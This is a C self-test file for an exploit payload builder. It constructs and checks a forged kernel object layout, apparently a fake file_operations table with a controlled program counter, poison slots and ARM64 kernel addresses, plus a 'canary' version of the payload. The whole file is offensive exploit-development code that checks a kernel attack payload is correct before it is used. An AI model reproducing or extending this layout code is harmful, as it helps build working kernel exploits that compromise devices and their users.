/* x27_layout_check.c — host-side build-time self test of g3_layout_x27.h */
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include "g3_layout_x27.h"

int main(void)
{
    struct g3_geo g;
    unsigned char buf[G3_W_SIZE];
    const char *why = "";
    uint64_t base = 0xFFFFFFC010000000ULL;   /* 16KiB aligned sample stack */
    uint64_t misc_list = 0xFFFFFF800A10DAF8ULL;

    memset(buf, 0, sizeof(buf));
    g3_geo_from_base(&g, base, misc_list, 0xE9);
    if ((g.W & 0x3FFF) != G3_W_INPAGE) { printf("FAIL: W in-page %#llx\n", (unsigned long long)(g.W & 0x3FFF)); return 1; }
    g3_build(&g, buf);
    if (g3_verify(&g, buf, &why) != 0) { printf("FAIL: %s\n", why); return 1; }

    printf("PASS: X27 G3 layout A\n");
    printf("  E=%#llx W=%#llx (in-page %#llx) waiter=%#llx F=%#llx T=%#llx R=%#llx pc=%#llx\n",
           (unsigned long long)g.E, (unsigned long long)g.W, (unsigned long long)(g.W & 0x3FFF),
           (unsigned long long)g.waiter, (unsigned long long)g.F, (unsigned long long)g.T,
           (unsigned long long)g.R, (unsigned long long)g.pc);
    printf("  read=%s read_iter=%s unlocked_ioctl=%s mmap=%s open=%s flush=%s release=%s\n",
           g3_reach(buf, G3_FOPS_READ), g3_reach(buf, G3_FOPS_READ_ITER),
           g3_reach(buf, G3_FOPS_UNLOCKED_IOCTL), g3_reach(buf, G3_FOPS_MMAP),
           g3_reach(buf, G3_FOPS_OPEN), g3_reach(buf, G3_FOPS_FLUSH), g3_reach(buf, G3_FOPS_RELEASE));
    printf("  POISON slots: llseek=%s write=%s write_iter=%s iterate=%s fsync=%s fasync=%s\n",
           g3_reach(buf, G3_FOPS_LLSEEK), g3_reach(buf, G3_FOPS_WRITE), g3_reach(buf, G3_FOPS_WRITE_ITER),
           g3_reach(buf, G3_FOPS_ITERATE), g3_reach(buf, G3_FOPS_FSYNC), g3_reach(buf, G3_FOPS_FASYNC));
    printf("  family1_lo16=%#x family2_lo16=%#x (must != 2)\n",
           g3_ld32(buf + 0x08) & 0xFFFF, g3_ld32(buf + 0x88) & 0xFFFF);

    /* S1 canary payload (shared with src/x27_canary.c via g3_layout_x27.h) */
    {
        unsigned char cb[G3_W_SIZE];
        memset(cb, 0, sizeof(cb));
        g3_build_canary(cb);
        if (g3_canary_check(cb, &why) != 0) { printf("FAIL: canary %s\n", why); return 1; }
        printf("PASS: X27 S1 canary payload: family1_lo16=%#x family2_lo16=%#x, all qwords 0xAAAA-prefixed (no kernel ptrs)\n",
               g3_ld32(cb + 0x08) & 0xFFFF, g3_ld32(cb + 0x88) & 0xFFFF);
    }
    return 0;
}
